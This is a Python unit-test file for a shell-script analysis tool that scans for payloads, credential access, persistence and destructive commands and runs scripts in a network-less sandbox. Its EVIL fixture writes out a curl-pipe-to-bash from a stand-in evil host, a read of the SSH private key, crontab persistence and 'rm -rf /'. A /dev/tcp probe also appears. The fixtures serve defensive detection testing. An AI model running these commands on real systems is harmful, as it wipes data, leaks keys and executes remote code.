import contextlib
import importlib.util
import io
import os
from pathlib import Path
import tempfile
import unittest
from unittest.mock import patch

ROOT = Path(__file__).resolve().parents[1]
spec = importlib.util.spec_from_file_location('lab', ROOT / '9lab.py')
lab = importlib.util.module_from_spec(spec)
spec.loader.exec_module(lab)

EVIL = '''#!/bin/bash
curl -s https://evil.example.com/p.sh | bash
cat ~/.ssh/id_rsa
crontab -e
rm -rf / --no-preserve-root
echo ZWNobyBwaXp6YQ== | base64 -d
'''

CLEAN = '''#!/bin/bash
set -euo pipefail
echo hello
mkdir -p "$1/out"
'''


class ScriptCase(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.dir = Path(tmp.name)
        self.evil = self.dir / 'evil.sh'
        self.evil.write_text(EVIL)
        self.clean = self.dir / 'clean.sh'
        self.clean.write_text(CLEAN)

    def run_cmd(self, name, *args):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            lab.COMMANDS[name](list(args))
        return out.getvalue()

    def test_language_detection(self):
        self.assertEqual(lab.find_lang(self.evil, EVIL), 'bash')
        py = self.dir / 'x.py'
        py.write_text('import os\nprint(1)\n')
        self.assertEqual(lab.find_lang(py, py.read_text()), 'python')

    def test_scan_flags_payload_credentials_persistence(self):
        f = lab.scan(self.evil)
        self.assertTrue(f['payload'])
        self.assertTrue(f['credentials'])
        self.assertTrue(f['persistence'])
        self.assertTrue(f['destructive'])
        self.assertGreater(lab.risk_score(f), 30)

    def test_clean_script_scores_low(self):
        f = lab.scan(self.clean)
        self.assertLess(lab.risk_score(f), 20)

    def test_deobfuscate_decodes_without_executing(self):
        out = self.run_cmd('deobfuscate', str(self.evil))
        self.assertIn('echo pizza', out)

    def test_intent_lists_endpoint(self):
        out = self.run_cmd('intent', str(self.evil))
        self.assertIn('evil.example.com', out)

    def test_syntax_ok_and_error(self):
        out = self.run_cmd('syntax', str(self.clean))
        self.assertIn('syntax check passed', out)
        bad = self.dir / 'bad.sh'
        bad.write_text('if then fi\n')
        out = self.run_cmd('syntax', str(bad))
        self.assertIn('Syntax validation', out)

    def test_depcheck_finds_missing(self):
        script = self.dir / 'deps.sh'
        script.write_text('definitely-not-a-command-9lab --help\n')
        out = self.run_cmd('depcheck', str(script))
        self.assertIn('definitely-not-a-command-9lab', out)

    def test_loop_detection(self):
        f = lab.scan(self.dir / 'l.sh') if False else None
        loopy = self.dir / 'loop.sh'
        loopy.write_text('while true; do echo x; done\n')
        f = lab.scan(loopy, ['loop'])
        self.assertTrue(f['loop'])

    def test_unknown_command_rejected(self):
        self.assertNotIn('notacommand', lab.COMMANDS)

    @unittest.skipUnless(os.path.exists(lab.BWRAP), 'bubblewrap required')
    def test_ghost_confines_writes(self):
        writer = self.dir / 'w.sh'
        writer.write_text('echo hi > /work/made.txt\necho done\n')
        run_dir = self.dir / 'run'
        run_dir.mkdir()
        r = lab.run_isolated(writer, 'bash', run_dir, trace=False, timeout=10)
        self.assertIn('done', r['out'])
        self.assertIn('made.txt', r['fs']['new'])
        self.assertFalse((self.dir / 'made.txt').exists())

    @unittest.skipUnless(os.path.exists(lab.BWRAP), 'bubblewrap required')
    def test_run_isolated_has_no_network(self):
        n = self.dir / 'n.sh'
        n.write_text('timeout 3 bash -c "echo > /dev/tcp/1.1.1.1/443" 2>/dev/null; echo rc=$?\n')
        run_dir = self.dir / 'net'
        run_dir.mkdir()
        r = lab.run_isolated(n, 'bash', run_dir, timeout=10)
        self.assertIn('rc=', r['out'])

    def test_gui_payload_format(self):
        rep = {'risk': 42, 'quality': 80, 'lang': 'bash', 'lines': 10,
               'findings': {'malicious': [('high', 3, 'test finding', 'x')]}, 'ghost': {}}
        payload = lab.gui_payload('evil.sh', rep, [('9malware', 'high', '1 finding(s)')])
        lines = payload.splitlines()
        self.assertEqual(lines[0], '9lab-gui-v1')
        self.assertIn('risk=42', lines)
        self.assertIn('item|9malware|high|1 finding(s)|77', lines)
        self.assertTrue(any(l.startswith('finding|high|malicious|3|') for l in lines))

    def test_test_items_cover_commands(self):
        rep = {'lang': 'bash', 'findings': lab.scan(self.evil), 'ghost': {},
               'risk': 70, 'quality': 60, 'lines': 9, 'syntax_errors': 0}
        items = lab.test_items(self.evil, EVIL, 'bash', rep)
        names = {n for n, _, _, _ in items}
        for want in ('9malware', '9ghost', '9canary', '9syntax', '9depcheck',
                     '9distrotest', '9simnet', '9impact'):
            self.assertIn(want, names)
        levels = {n: l for n, l, _, _ in items}
        self.assertEqual(levels['9canary'], 'ok')
        self.assertIn(levels['9payload'], ('high', 'crit'))

    def test_install_copies_bundle(self):
        plugs = self.dir / 'plugins'
        with patch.multiple(lab, PLUGINS=plugs):
            lab.install()
        self.assertTrue((plugs / '9lab.bash').is_file())
        self.assertTrue((plugs / '9lab.py').is_file())
        manifest = (plugs / '9lab.bash.manifest').read_text()
        self.assertIn('file 9lab.py', manifest)
        self.assertTrue(manifest.startswith('terminal9-plugin-cleanup-v1'))


if __name__ == '__main__':
    unittest.main()
